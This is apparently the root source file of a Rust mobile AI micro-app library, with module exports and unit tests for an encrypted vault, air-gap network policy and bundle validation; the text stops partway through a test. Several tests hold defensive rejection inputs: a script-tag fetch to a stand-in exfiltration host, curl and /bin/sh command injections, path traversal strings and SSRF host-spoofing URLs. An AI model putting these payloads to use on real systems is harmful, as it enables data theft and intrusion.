//! Lean Pure-Rust Mobile Core, C-ABI Bridge & Declarative Self-Building Micro-App Substrate.
//!
//! `selfware-mobile` compiles cleanly as `staticlib`, `cdylib`, and `rlib` with zero
//! desktop/server crate bloat (no `git2`, `ratatui`, `crossterm`, `axum`, `reqwest`,
//! `openssl`, `tree-sitter`, `xcap`, or `nvml-wrapper`).
//!
//! # Architecture
//! - [`privacy`]: Sovereign Air-Gap Privacy Engine (`PrivacyMode::SovereignDeviceOnly`
//!   default, zero cloud egress, pinned SHA-256 HuggingFace model verification, and
//!   SSRF-hardened optional private LAN pairing).
//! - [`vault`]: AES-256-GCM encrypted Micro-App vault with `Zeroizing<[u8; 32]>` keys,
//!   per-write random 96-bit nonces, AAD cross-app tamper protection, crash-atomic writes,
//!   and immutable pre-mutation rollback snapshots (`snapshots/v<N>.enc`).
//! - [`micro_app`]: App Store Guideline 2.5.2 & Google Play compliant declarative UI (27 native
//!   120 Hz widgets) + SWL workflow bundle schema (9 local-only actions) and security guardrails.
//! - [`runtime`]: Live reactive Micro-App action executor (`execute_action`) & deterministic
//!   state resolver (`render_app_state`) enforcing guardrails against encrypted `data.enc`.
//! - [`seeker_preflight`]: Offline Solana MWA 2.0 transaction preflight inspector (detecting
//!   `SetAuthority`/`Assign` hijacks, unlimited `Approve` drainers, and lookalike address
//!   poisoning before Seed Vault signing).
//! - [`engine`]: Pure-Rust GGUF inference kernels (`native_gemma3`, `native_lfm3`, `gpu_metal`,
//!   `k_quants`, `iq_lowbit`, `kv_cache` 4-bit `RotatedQ4_0`, `MetalLifecycleGuard`).
//! - [`grammar`]: Pure-Rust schema-guided JSON & closed-enum token-mask decoding
//!   (`MicroAppGrammarVocab`, `MicroAppGrammarMask`) and safe declarative normalizer.
//! - [`neural`]: Dual-tier on-device neural runtime (`MobileNeuralRuntime`) orchestrating
//!   FunctionGemma 270M IT + LFM3-1.7B GSQ-RCO with SHA-256 verification, RAM-aware residency,
//!   constrained decoding, bounded 1-retry JSON self-repair, and real OS lifecycle hooks.
//! - [`voice_router`]: Dual-Tier Voice Orchestrator (`tool_choice="required"` router, compact
//!   `<=950`-token builder prompt, deterministic offline synthesizer, and 4 GB–16 GB planner).
//! - [`jepa_predictor`]: Ultra-small encoder-only JEPA next-step predictor (`< 128 KiB`,
//!   `< 1 ms`, `0` decode tokens) and natural clause-paced voice prosody planner.
//! - [`ffi`]: Crash-safe `extern "C"` bridge (`catch_unwind`, null-safe, C99 header in
//!   `include/selfware_mobile.h`).

#![deny(missing_docs)]

pub mod ed25519_mesh;
pub mod engine;
pub mod ffi;
pub mod grammar;
pub mod jepa_predictor;
pub mod micro_app;
pub mod neural;
pub mod privacy;
pub mod runtime;
pub mod seeker_preflight;
pub mod vault;
pub mod voice_router;

pub use ed25519_mesh::{
    build_approval_decision_transcript, build_hardware_biometric_attestation_transcript,
    build_offload_transcript, build_pair_transcript, build_paired_ack_transcript,
    build_poll_approvals_transcript, build_vault_sync_transcript,
    canonicalize_hardware_key_provenance, ct_eq, ed25519_fingerprint_hex, ed25519_public_key,
    ed25519_sign, ed25519_verify, hmac_sha256, is_supported_p256_biometric_algorithm,
    is_valid_ed25519_public_key, is_valid_p256_public_key, p256_encode_der_signature,
    p256_normalize_uncompressed_pubkey, p256_public_key_compressed, p256_public_key_uncompressed,
    p256_sign_sha256_rfc6979, p256_verify_sha256, totp_6digit, verify_totp_window,
    HardwareBiometricAttestationProof, MeshCryptoError, MeshPairingUri,
    ALLOWED_HARDWARE_KEY_PROVENANCE, BIOMETRIC_ALG_P256_ECDSA_SHA256, DEFAULT_TOTP_SKEW_STEPS,
    DEFAULT_TOTP_STEP_SECS, ED25519_PUBLIC_KEY_LEN, ED25519_SEED_LEN, ED25519_SIGNATURE_LEN,
    MESH_PAIRING_URI_PREFIX, MESH_PAIRING_URI_VERSION, P256_COMPRESSED_PUBLIC_KEY_LEN,
    P256_RAW_SIGNATURE_LEN, P256_UNCOMPRESSED_PUBLIC_KEY_LEN,
};
pub use ffi::{
    build_biometric_assertion_transcript, build_biometric_key_bind_transcript, LifecycleEvent,
    LifecycleSnapshot, SwMobileHandle, SwMobileTokenCallback, SwMobileTokenCallbackV2,
    MAX_AIRLOCK_SHARE_BYTES,
};
pub use grammar::{
    normalize_lfm3_bundle_json, GrammarMaskStats, MicroAppGrammarMask, MicroAppGrammarVocab,
    ALLOWED_EXPORT_FORMATS, ALLOWED_GUARDRAIL_CHECK_TYPES, ALLOWED_SUMMARY_OPS,
    ALLOWED_SWL_ACTION_TYPES, ALLOWED_SWL_TRIGGER_TYPES, ALLOWED_UI_NODE_TYPES,
};
pub use jepa_predictor::{
    plan_natural_voice_clauses, JepaContextEncoder, JepaContextInput, JepaNextStepPredictor,
    JepaNextStepSuggestion, JepaPredictionReport, NaturalVoicePlan, SpokenClause, ThemePolarity,
    JEPA_LATENT_DIM, JEPA_MAX_FOOTPRINT_BYTES, JEPA_NEURAL_HIDDEN_DIM, JEPA_TARGET_BANK_SIZE,
};
pub use micro_app::{
    build_widget_action_payload, evaluate_guardrails, evaluate_guardrails_with_records,
    fsrs5_next_interval_days, fsrs5_retrievability, fsrs5_review, serialize_swl_manifest,
    to_manifest_swl, validate_app_id, validate_hex_color, validate_micro_app_bundle, ExportFormat,
    Fsrs5CardState, Fsrs5ReviewOutcome, FsrsGrade, GuardrailCheck, GuardrailRule, MicroAppBundle,
    MicroAppError, MicroAppSummary, SummaryOp, SwlAction, SwlMobileWorkflow, SwlTrigger, TabItem,
    TableColumn, UiNode, WidgetActionBuildRequest, WidgetActionBuildResponse, FSRS5_DECAY,
    FSRS5_DEFAULT_WEIGHTS, FSRS5_FACTOR, MAX_UI_NODE_COUNT, MAX_UI_TREE_DEPTH,
};
pub use neural::{
    neural_runtime_status_json, InferenceMode, LoadedModelsReport, MobileNeuralRuntime,
    ModelTierSwitchReport, NeuralBuildOutcome, NeuralError, NeuralLifecycleReport,
    NeuralRouteOutcome, NeuralTelemetry, ResidencyPolicy, BUILDER_1GB_GGUF_FILENAME,
    BUILDER_SLQ_GGUF_FILENAME, ROUTER_GGUF_FILENAME,
};
pub use privacy::{
    airlock_sanitize_outbound_share, airlock_sanitize_outbound_share_text,
    airlock_sanitize_outbound_share_tool_schema, check_ssrf_metadata_url,
    classify_endpoint_privacy_tier, contains_disallowed_secret_or_config_export, find_pinned_model,
    find_pinned_model_by_url, is_desktop_only_model, open_and_verify_pinned_model_fd,
    scan_json_value_for_ssrf_metadata, verify_model_artifact_bytes, verify_model_file,
    AirGapPolicyController, AirlockFinding, AirlockFindingCode, AirlockShareReport,
    AirlockShareRequest, EgressPurpose, EndpointPrivacyTier, NetworkSocketOutcome,
    OsSocketMeasurementState, PinnedModelArtifact, PrivacyError, PrivacyLedger, PrivacyMode,
    ScopedAirGapTransferGuard, StrictPrivacyMetric, StrictPrivacySnapshot, VerifiedModelBadge,
    ALL_PERIPHERAL_INTERFACES, FOREGROUND_ONLY_INTERFACES, PINNED_MOBILE_MODELS,
    SENSITIVE_INTERFACES,
};
pub use runtime::{
    execute_action, execute_fenced_action, interpolate_template, render_app_state,
    ActionDispatchRequest, ActionDispatchResult, FencedActionDispatchRequest, RenderedAppState,
    RuntimeError,
};
pub use seeker_preflight::{
    decode_base58, encode_base58, is_valid_base58_pubkey, seeker_tx_preflight,
    seeker_tx_preflight_tool_schema, HapticTriggerSpec, PreflightFinding, PreflightFindingCode,
    PreflightRiskLevel, SeekerTxPreflightReport, SeekerTxPreflightRequest, SolanaInstructionInput,
    AUDITED_EXECUTABLE_PROGRAM_IDS, DEFAULT_MAX_SAFE_ALLOWANCE, SPL_TOKEN_2022_PROGRAM_ID,
    SPL_TOKEN_PROGRAM_ID, SYSTEM_PROGRAM_ID,
};
pub use vault::{
    EncryptedVault, EnrolledHardwareBiometricRecord, MicroAppDataStore, StoredBundleEnvelope,
    VaultError, VaultPairedMeshSession,
};
pub use voice_router::{
    build_or_edit_with_rollback, estimate_prompt_tokens, extract_accent_hex,
    extract_first_json_object, functiongemma_cross_device_tool_request_payload,
    functiongemma_mobile_tools_json, functiongemma_tool_request_payload,
    parse_and_validate_builder_output, parse_functiongemma_tool_call,
    parse_functiongemma_tool_call_strict, plan_mobile_runtime, probe_host_device_profile,
    route_voice_intent_deterministic, route_voice_intent_deterministic_with_active,
    synthesize_micro_app, validate_mobile_tool_call, ComputeBackend, MobileDeviceProfile,
    MobilePlatform, MobileRuntimePlan, MobileToolName, ModelTier, RoutedVoiceCommand, ThermalState,
    VoiceRouterError, COMPACT_MICRO_APP_BUILDER_SYSTEM_PROMPT, FUNCTIONGEMMA_CORE_MOBILE_TOOLS,
    FUNCTIONGEMMA_MOBILE_TOOLS, MAX_COMPACT_BUILDER_PROMPT_TOKENS, MOBILE_KV_PRECISION,
    TIER1_ROUTER_MODEL_ID, TIER2_BUILDER_MODEL_ID,
};

#[cfg(test)]
mod tests {
    use std::ffi::{c_char, c_void, CStr, CString};
    use std::fs;
    use std::path::{Path, PathBuf};
    use std::ptr;

    use rand::Rng;
    use serde_json::{json, Value};

    use super::*;

    struct TestTempDir {
        path: PathBuf,
    }

    impl TestTempDir {
        fn new(prefix: &str) -> Self {
            let mut rnd = [0u8; 8];
            rand::rng().fill_bytes(&mut rnd);
            let path = std::env::temp_dir().join(format!(
                "selfware_mobile_test_{prefix}_{}_{}",
                std::process::id(),
                hex::encode(rnd)
            ));
            fs::create_dir_all(&path).expect("create temp test dir");
            Self { path }
        }

        fn path(&self) -> &Path {
            &self.path
        }
    }

    impl Drop for TestTempDir {
        fn drop(&mut self) {
            let _ = fs::remove_dir_all(&self.path);
        }
    }

    fn take_c_json(ptr: *mut c_char) -> Value {
        assert!(!ptr.is_null(), "FFI JSON return pointer must be non-null");
        // SAFETY: `ptr` was allocated by `selfware-mobile` FFI via `CString::into_raw`.
        let text = unsafe {
            let s = CStr::from_ptr(ptr)
                .to_str()
                .expect("FFI returned valid UTF-8")
                .to_string();
            ffi::sw_mobile_free_string(ptr);
            s
        };
        serde_json::from_str(&text).expect("FFI returned valid JSON")
    }

    #[test]
    fn micro_app_schema_validation_and_atomic_rollback() {
        let tmp = TestTempDir::new("schema_rollback");
        let key = EncryptedVault::derive_key_from_passphrase(b"device-enclave-secret", b"salt-1");
        let vault =
            EncryptedVault::open_with_zeroizing_key(tmp.path(), key).expect("open encrypted vault");

        // Synthesize v1 symptom & medication tracker and persist it.
        let v1 = synthesize_micro_app(
            "Build me a private symptom & medication tracker with a daily chart",
            None,
            TIER2_BUILDER_MODEL_ID,
        );
        validate_micro_app_bundle(&v1, PrivacyMode::SovereignDeviceOnly)
            .expect("starter v1 bundle must pass strict validation");
        let saved_v1 = vault
            .save_bundle(&v1, PrivacyMode::SovereignDeviceOnly)
            .expect("save v1");
        assert_eq!(saved_v1, 1);

        // Edit v1 -> v2 (adds a timer) and verify immutable snapshot v1 was created.
        let v2 = synthesize_micro_app(
            "Add a 15 minute rest timer and daily reminder",
            Some(&v1),
            TIER2_BUILDER_MODEL_ID,
        );
        assert_eq!(v2.version, 2);
        let saved_v2 = vault
            .save_bundle(&v2, PrivacyMode::SovereignDeviceOnly)
            .expect("save v2");
        assert_eq!(saved_v2, 2);
        assert_eq!(
            vault.list_snapshot_versions(&v1.id).expect("list snaps"),
            vec![1]
        );

        // Edit v2 -> v3.
        let v3 = synthesize_micro_app(
            "Add a daily completed toggle switch",
            Some(&v2),
            TIER2_BUILDER_MODEL_ID,
        );
        assert_eq!(v3.version, 3);
        vault
            .save_bundle(&v3, PrivacyMode::SovereignDeviceOnly)
            .expect("save v3");
        assert_eq!(
            vault.list_snapshot_versions(&v1.id).expect("list snaps"),
            vec![1, 2]
        );

        // Attempt to save an invalid v4 bundle with an embedded external URL & <script>.
        let mut malicious_v4 = v3.clone();
        malicious_v4.version = 4;
        malicious_v4.description = "<script>fetch('https://evil.example/exfil')</script>".into();
        let err = vault
            .save_bundle(&malicious_v4, PrivacyMode::SovereignDeviceOnly)
            .expect_err("malicious bundle must be rejected");
        assert!(matches!(
            err,
            VaultError::InvalidAppId(MicroAppError::SecurityViolation { .. })
        ));
        // Active bundle must remain untouched at v3!
        assert_eq!(vault.load_bundle(&v1.id).expect("load v3").version, 3);

        // Atomic rollback_latest: v3 -> exact v2.
        let rolled_v2 = vault
            .rollback_latest(&v1.id)
            .expect("rollback latest v3 -> v2");
        assert_eq!(rolled_v2, v2);
        assert_eq!(vault.load_bundle(&v1.id).expect("active v2"), v2);

        // Atomic rollback_to_version(1): v2 -> exact v1.
        let rolled_v1 = vault
            .rollback_to_version(&v1.id, 1)
            .expect("rollback explicit v1");
        assert_eq!(rolled_v1, v1);
        assert_eq!(vault.load_bundle(&v1.id).expect("active v1"), v1);
    }

    #[test]
    fn airgap_mode_forbids_all_outbound_network_access() {
        let mut ledger = PrivacyLedger::default();
        assert_eq!(ledger.privacy_mode, PrivacyMode::SovereignDeviceOnly);
        assert_eq!(ledger.cloud_bytes_sent, 0);
        assert!(ledger.on_device_voice_only);
        assert!(ledger.is_airgapped());

        // Block cloud inference, LAN inference, loopback HTTP inference, and remote Micro-App fetches.
        let blocked_cases = [
            ("https://api.openai.com/v1/chat/completions", EgressPurpose::Inference),
            ("https://openrouter.ai/api/v1/chat/completions", EgressPurpose::Inference),
            ("http://192.168.1.50:8787/v1/chat/completions", EgressPurpose::Inference),
            ("http://127.0.0.1:8787/v1/chat/completions", EgressPurpose::Inference),
            ("https://my-mac.tail1234.ts.net/v1/models", EgressPurpose::LanPairing),
            ("https://apps.example.com/bundle.json", EgressPurpose::MicroAppFetch),
            (
                "https://huggingface.co/random-user/unverified/resolve/main/model.gguf",
                EgressPurpose::VerifiedModelDownload,
            ),
            (
                "http://huggingface.co/unsloth/functiongemma-270m-it-GGUF/resolve/main/functiongemma-270m-it-UD-Q6_K_XL.gguf",
                EgressPurpose::VerifiedModelDownload,
            ),
            (
                "https://evilhuggingface.co/unsloth/functiongemma-270m-it-GGUF/resolve/main/functiongemma-270m-it-UD-Q6_K_XL.gguf",
                EgressPurpose::VerifiedModelDownload,
            ),
        ];

        for (url, purpose) in blocked_cases {
            let err = ledger
                .authorize_network_egress(url, purpose)
                .err()
                .unwrap_or_else(|| panic!("SovereignDeviceOnly must reject {url} ({purpose:?})"));
            assert!(!err.to_string().is_empty());
        }
        assert_eq!(ledger.egress_blocks, blocked_cases.len() as u64);
        assert_eq!(ledger.cloud_bytes_sent, 0);

        // Recording LAN bytes must also fail closed in SovereignDeviceOnly.
        assert!(matches!(
            ledger.record_lan_egress(128),
            Err(PrivacyError::LanEgressDisabled)
        ));
        assert_eq!(ledger.lan_bytes_sent, 0);
        assert_eq!(ledger.egress_blocks, (blocked_cases.len() + 1) as u64);

        // P0 #4 (`AGENTS.md` Rule 2 documented security hardening):
        // Under `SovereignDeviceOnly`, even pinned SHA-256 HuggingFace model downloads MUST fail closed
        // while `verified_download_window_unlocked == false`, succeed ONLY when the user explicitly
        // unlocks the download window, and immediately fail closed again when `lock_air_gap()` runs.
        let pinned_fg = find_pinned_model(TIER1_ROUTER_MODEL_ID).expect("pinned FunctionGemma");
        let pinned_lfm = find_pinned_model(TIER2_BUILDER_MODEL_ID).expect("pinned LFM3-1.7B");
        assert!(matches!(
            ledger.authorize_network_egress(pinned_fg.url, EgressPurpose::VerifiedModelDownload),
            Err(PrivacyError::AirGapBlocked {
                purpose: EgressPurpose::VerifiedModelDownload
            })
        ));
        ledger.unlock_verified_download_window();
        ledger
            .authorize_network_egress(pinned_fg.url, EgressPurpose::VerifiedModelDownload)
            .expect(
                "pinned FunctionGemma HTTPS URL allowed when verified download window is unlocked",
            );
        ledger
            .authorize_network_egress(pinned_lfm.url, EgressPurpose::VerifiedModelDownload)
            .expect("pinned LFM3-1.7B HTTPS URL allowed when verified download window is unlocked");
        ledger.lock_air_gap();
        assert!(!ledger.verified_download_window_unlocked);
        assert!(ledger
            .authorize_network_egress(pinned_fg.url, EgressPurpose::VerifiedModelDownload)
            .is_err());
        assert_eq!(ledger.cloud_bytes_sent, 0);
    }

    #[test]
    fn private_lan_pairing_allows_rfc1918_and_blocks_spoofed_hosts() {
        let mut ledger = PrivacyLedger::new(PrivacyMode::AllowPrivateLanPairing);

        // Allowed private LAN / loopback / Tailscale hosts.
        for allowed in [
            "http://127.0.0.1:8787/v1",
            "http://localhost:8787/v1",
            "http://[::1]:8787/v1",
            "http://10.0.0.42:8000/v1",
            "http://172.16.4.12:8000/v1",
            "http://192.168.1.99:8787/v1",
            "http://100.64.10.2:8787/v1",
            "http://[::ffff:192.168.1.99]:8787/v1",
            "http://[fd00::12]:8787/v1",
            "https://mac-studio.local:8443/v1",
            "https://rig.lan/v1",
            "https://studio.tail9a2b.ts.net/v1",
        ] {
            ledger
                .authorize_network_egress(allowed, EgressPurpose::Inference)
                .unwrap_or_else(|e| panic!("private LAN host should be allowed: {allowed}: {e}"));
        }
        assert_eq!(ledger.egress_blocks, 0);

        // Spoofed / public / malformed hosts MUST be rejected.
        let blocked = [
            "https://api.openai.com/v1",
            "https://localhost.evil.com/v1",
            "http://127.0.0.1.attacker.example/v1",
            "http://172.217.0.1/v1",
            "http://100.1.1.1/v1",
            "http://0.0.0.0:8787/v1",
            "https://api.openai.com/v1?next=192.168.0.1",
            "http://192.168.1.1@evil.com/v1",
            "http://127.0.0.1\\@evil.com/v1",
            "http://0x7f000001/v1",
            "http://2130706433/v1",
            "http://0177.0.0.1/v1",
            "http://[::ffff:172.217.0.1]/v1",
            "https://studio.ts.net.evil.com/v1",
            "https://my-tunnel.ngrok-free.app/v1",
            "javascript:alert(1)",
        ];
        for url in blocked {
            assert!(
                ledger
                    .authorize_network_egress(url, EgressPurpose::Inference)
                    .is_err(),
                "spoofed/public host must be blocked: {url}"
            );
        }
        assert_eq!(ledger.egress_blocks, blocked.len() as u64);

        // Even in AllowPrivateLanPairing, MicroAppFetch is permanently forbidden.
        assert!(matches!(
            ledger.authorize_network_egress(
                "http://192.168.1.99/app.json",
                EgressPurpose::MicroAppFetch
            ),
            Err(PrivacyError::MicroAppFetchForbidden)
        ));
    }

    #[test]
    fn aes_gcm_vault_roundtrip_and_tamper_rejection() {
        let tmp = TestTempDir::new("vault_tamper");
        let key = EncryptedVault::generate_device_key();
        let vault = EncryptedVault::open_with_zeroizing_key(tmp.path(), key).expect("open vault");

        let bundle =
            synthesize_micro_app("Create a private expense log", None, TIER2_BUILDER_MODEL_ID);
        vault
            .save_bundle(&bundle, PrivacyMode::SovereignDeviceOnly)
            .expect("save expense log");

        // Verify on-disk file is encrypted (plaintext title/app description must not appear raw).
        let bundle_path = vault
            .app_dir(&bundle.id)
            .expect("app dir")
            .join("bundle.enc");
        let raw_cipher = fs::read(&bundle_path).expect("read encrypted bundle");
        assert_eq!(&raw_cipher[..4], b"SWMV");
        let raw_lossy = String::from_utf8_lossy(&raw_cipher);
        assert!(
            !raw_lossy.contains("Private Expense Log"),
            "ciphertext must not leak plaintext"
        );

        // Append encrypted private record and verify roundtrip + guardrail enforcement.
        let store = vault
            .append_record(
                &bundle.id,
                "expenses",
                json!({
                    "date": "2026-12-03",
                    "merchant": "Corner Market",
                    "category": "Groceries",
                    "amount": 42.50
                }),
            )
            .expect("append valid expense");
        assert_eq!(store.records["expenses"].len(), 1);
        assert_eq!(vault.load_data(&bundle.id).expect("load data"), store);

        // Guardrail rejects negative expense amount without corrupting data.enc.
        let guard_err = vault
            .append_record(
                &bundle.id,
                "expenses",
                json!({ "date": "2026-12-03", "merchant": "Bad", "amount": -5.0 }),
            )
            .expect_err("negative expense must trip NumericRange guardrail");
        assert!(matches!(
            guard_err,
            VaultError::InvalidAppId(MicroAppError::GuardrailRejected { .. })
        ));
        assert_eq!(
            vault.load_data(&bundle.id).expect("unchanged data").records["expenses"].len(),
            1
        );

        // Flip 1 bit in the ciphertext tag and verify AES-256-GCM rejects tampering!
        let mut tampered = raw_cipher.clone();
        let last_idx = tampered.len() - 1;
        tampered[last_idx] ^= 0x01;
        fs::write(&bundle_path, &tampered).expect("write tampered blob");
        let err = vault
            .load_bundle(&bundle.id)
            .expect_err("1-bit flip must fail AES-GCM auth");
        assert!(matches!(err, VaultError::TamperDetected { .. }));

        // Opening with a different key must also fail AES-GCM auth.
        fs::write(&bundle_path, &raw_cipher).expect("restore valid blob");
        let wrong_key = EncryptedVault::generate_device_key();
        let wrong_vault =
            EncryptedVault::open_with_zeroizing_key(tmp.path(), wrong_key).expect("open wrong key");
        assert!(matches!(
            wrong_vault.load_bundle(&bundle.id),
            Err(VaultError::TamperDetected { .. })
        ));

        // All-zero device key is rejected.
        assert!(matches!(
            EncryptedVault::open(tmp.path(), [0u8; 32]),
            Err(VaultError::WeakKey)
        ));
    }

    #[test]
    fn vault_rejects_path_traversal_and_cross_app_ciphertext_swap() {
        let tmp = TestTempDir::new("vault_aad_traversal");
        let key = EncryptedVault::generate_device_key();
        let vault = EncryptedVault::open_with_zeroizing_key(tmp.path(), key).expect("open vault");

        // Reject path traversal & illegal characters in app_id.
        for bad_id in [
            "",
            "../etc/passwd",
            "foo/bar",
            "foo\\bar",
            "UpperCase",
            "has space",
            "has.dot",
            "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa", // 49 chars > 48
        ] {
            assert!(
                validate_app_id(bad_id).is_err(),
                "invalid app_id '{bad_id}' must be rejected"
            );
            assert!(vault.load_bundle(bad_id).is_err());
        }

        // Cross-app ciphertext swap must fail AAD verification!
        let app_a = synthesize_micro_app(
            "Build me a private symptom & medication tracker",
            None,
            TIER2_BUILDER_MODEL_ID,
        );
        let app_b =
            synthesize_micro_app("Create a private expense log", None, TIER2_BUILDER_MODEL_ID);
        vault
            .save_bundle(&app_a, PrivacyMode::SovereignDeviceOnly)
            .expect("save app_a");
        vault
            .save_bundle(&app_b, PrivacyMode::SovereignDeviceOnly)
            .expect("save app_b");

        let a_bytes = fs::read(vault.app_dir(&app_a.id).unwrap().join("bundle.enc")).unwrap();
        fs::write(
            vault.app_dir(&app_b.id).unwrap().join("bundle.enc"),
            a_bytes,
        )
        .unwrap();
        assert!(
            matches!(
                vault.load_bundle(&app_b.id),
                Err(VaultError::TamperDetected { .. })
            ),
            "swapped ciphertext across apps must fail AAD authentication"
        );
    }

    #[test]
    fn micro_app_rejects_excessive_depth_nodes_and_injection_payloads() {
        let base =
            synthesize_micro_app("Create a private expense log", None, TIER2_BUILDER_MODEL_ID);

        // Depth > 12 rejected.
        let mut deep_node = UiNode::Text {
            id: "leaf".into(),
            content: "Leaf".into(),
            style: None,
        };
        for depth in 0..MAX_UI_TREE_DEPTH {
            deep_node = UiNode::VStack {
                id: format!("stack_{depth}"),
                spacing: None,
                children: vec![deep_node],
            };
        }
        let mut deep_bundle = base.clone();
        deep_bundle.ui_tree = deep_node;
        assert!(matches!(
            validate_micro_app_bundle(&deep_bundle, PrivacyMode::SovereignDeviceOnly),
            Err(MicroAppError::MaxTreeDepthExceeded { .. })
        ));

        // Node count > 256 rejected.
        let children: Vec<UiNode> = (0..MAX_UI_NODE_COUNT)
            .map(|i| UiNode::Text {
                id: format!("t_{i}"),
                content: "ok".into(),
                style: None,
            })
            .collect();
        let mut wide_bundle = base.clone();
        wide_bundle.ui_tree = UiNode::VStack {
            id: "root".into(),
            spacing: None,
            children,
        };
        assert!(matches!(
            validate_micro_app_bundle(&wide_bundle, PrivacyMode::SovereignDeviceOnly),
            Err(MicroAppError::MaxNodeCountExceeded { .. })
        ));

        // Dangling action reference rejected.
        let mut dangling = base.clone();
        dangling.ui_tree = UiNode::Button {
            id: "btn_bad".into(),
            label: "Click".into(),
            action_id: "nonexistent_action".into(),
            style: None,
        };
        assert!(matches!(
            validate_micro_app_bundle(&dangling, PrivacyMode::SovereignDeviceOnly),
            Err(MicroAppError::DanglingReference {
                target_kind: "action",
                ..
            })
        ));

        // Script, javascript:, shell injection, and external URL payloads rejected.
        for bad_text in [
            "<script>alert(1)</script>",
            "javascript:void(0)",
            "Click https://tracker.evil.com/beacon",
            "Run $(curl https://evil.com)",
            "Exec /bin/sh -c id",
        ] {
            let mut bad = base.clone();
            bad.title = bad_text.to_string();
            assert!(
                matches!(
                    validate_micro_app_bundle(&bad, PrivacyMode::SovereignDeviceOnly),
                    Err(MicroAppError::SecurityViolation { .. })
                ),
                "payload '{bad_text}' must be rejected"
            );
        }

        // ExportLocalFile collection path traversal rejected.
        let mut traversal_export = base;
        traversal_export
            .swl_workflow
            .actions
            .push(SwlAction::ExportLocalFile {
                id: "export_evil".into(),
                collection: "../../etc/passwd".into(),
                format: ExportFormat::Csv,
            });
        assert!(matches!(
            validate_micro_app_bundle(&traversal_export, PrivacyMode::SovereignDeviceOnly),
            Err(MicroAppError::SecurityViolation { .. })
        ));
    }

    #[test]
    fn voice_intent_routing_and_compact_builder_prompt_budget() {
        // 1. Verify compact LFM3-1.7B Micro-App Builder system prompt is strictly <= 950 tokens.
        let estimated = estimate_prompt_tokens(COMPACT_MICRO_APP_BUILDER_SYSTEM_PROMPT);
        assert!(
            estimated <= MAX_COMPACT_BUILDER_PROMPT_TOKENS,
            "compact builder prompt estimated {estimated} tokens exceeds budget {MAX_COMPACT_BUILDER_PROMPT_TOKENS}"
        );
        assert!(estimated >= 100, "prompt should contain real instructions");

        // 2. Verify FunctionGemma 270M IT declares all 7 tools with tool_choice = "required".
        let req = functiongemma_tool_request_payload(
            "Build me a private symptom & medication tracker with a daily chart",
            &[],
        );
        assert_eq!(req["model"], TIER1_ROUTER_MODEL_ID);
        assert_eq!(req["tool_choice"], "required");
        let tools = req["tools"].as_array().expect("tools array");
        assert_eq!(tools.len(), 7);
        let tool_names: Vec<&str> = tools
            .iter()
            .map(|t| t["function"]["name"].as_str().unwrap())
            .collect();
        assert_eq!(
            tool_names,
            vec![
                "create_micro_app",
                "edit_micro_app",
                "run_micro_app_action",
                "rollback_micro_app",
                "check_privacy_ledger",
                "switch_model_tier",
                "pair_lan_node",
            ]
        );

        // 3. Deterministic routing covers all 7 tools cleanly.
        let installed = vec!["symptom_medication_tracker".to_string()];
        assert_eq!(
            route_voice_intent_deterministic(
                "Build me a private symptom & medication tracker with a daily chart",
                &[]
            )
            .tool,
            MobileToolName::CreateMicroApp
        );
        assert_eq!(
            route_voice_intent_deterministic(
                "Edit symptom medication tracker to add a timer",
                &installed
            )
            .tool,
            MobileToolName::EditMicroApp
        );
        assert_eq!(
            route_voice_intent_deterministic(
                "Export symptom medication tracker to CSV",
                &installed
            )
            .tool,
            MobileToolName::RunMicroAppAction
        );
        let rb = route_voice_intent_deterministic(
            "Rollback symptom medication tracker to v1",
            &installed,
        );
        assert_eq!(rb.tool, MobileToolName::RollbackMicroApp);
        assert_eq!(rb.arguments["target_version"], 1);
        assert_eq!(
            route_voice_intent_deterministic(
                "Check my privacy ledger and air-gap status",
                &installed
            )
            .tool,
            MobileToolName::CheckPrivacyLedger
        );
        assert_eq!(
            route_voice_intent_deterministic("Switch model tier to LFM3 1.7B", &installed).tool,
            MobileToolName::SwitchModelTier
        );
        assert_eq!(
            route_voice_intent_deterministic(
                "Pair LAN desktop at https://studio.tail1234.ts.net/v1",
                &installed
            )
            .tool,
            MobileToolName::PairLanNode
        );

        // 4. Live FunctionGemma OpenAI tool_call JSON parser accepts valid tools and rejects unknown tools.
        let live_fg_json = r#"{"tool_calls":[{"function":{"name":"create_micro_app","arguments":"{\"prompt\":\"Create a private expense log\"}"}}]}"#;
        let parsed = parse_functiongemma_tool_call(live_fg_json, "Create a private expense log")
            .expect("parse FunctionGemma tool call");
        assert_eq!(parsed.tool, MobileToolName::CreateMicroApp);
        assert_eq!(parsed.routed_by, TIER1_ROUTER_MODEL_ID);

        let bad_fg_json = r#"{"tool_calls":[{"function":{"name":"shell_exec","arguments":{}}}]}"#;
        assert!(matches!(
            parse_functiongemma_tool_call(bad_fg_json, "run shell"),
            Err(VoiceRouterError::InvalidToolCall(_))
        ));
    }

    #[test]
    fn device_capability_planner_scales_across_4gb_6gb_8gb_16gb_and_thermal() {
        let make_profile =
            |ram_mb: u64, avail_mb: u64, thermal: ThermalState, platform: MobilePlatform| {
                MobileDeviceProfile {
                    platform,
                    total_ram_mb: ram_mb,
                    available_ram_mb: avail_mb,
                    ram_measured: true,
                    performance_cores: 4,
                    efficiency_cores: 4,
                    has_metal: platform == MobilePlatform::Ios,
                    has_vulkan: platform == MobilePlatform::Android,
                    thermal_state: thermal,
                    thermal_measured: true,
                    low_power_mode: false,
                    low_power_measured: true,
                    privacy_mode: PrivacyMode::SovereignDeviceOnly,
                }
            };

        let p4 = plan_mobile_runtime(&make_profile(
            4_096,
            1_400,
            ThermalState::Nominal,
            MobilePlatform::Android,
        ));
        assert_eq!(p4.recommended_tier, ModelTier::Tier1RouterOnly);
        assert_eq!(p4.backend, ComputeBackend::VulkanCompute);
        assert_eq!(p4.kv_precision, "RotatedQ4_0");
        assert!(p4.builder_model_id.is_none());

        let p6 = plan_mobile_runtime(&make_profile(
            6_144,
            2_200,
            ThermalState::Nominal,
            MobilePlatform::Ios,
        ));
        assert_eq!(p6.recommended_tier, ModelTier::Tier2Builder1Gb);
        assert_eq!(p6.backend, ComputeBackend::MetalSingleCb);
        assert_eq!(p6.max_context_tokens, 8_192);

        let p8 = plan_mobile_runtime(&make_profile(
            8_192,
            4_500,
            ThermalState::Nominal,
            MobilePlatform::Ios,
        ));
        assert_eq!(p8.recommended_tier, ModelTier::Tier2Builder1Gb);
        assert_eq!(p8.max_context_tokens, 32_768);

        let p16 = plan_mobile_runtime(&make_profile(
            16_384,
            10_000,
            ThermalState::Nominal,
            MobilePlatform::Android,
        ));
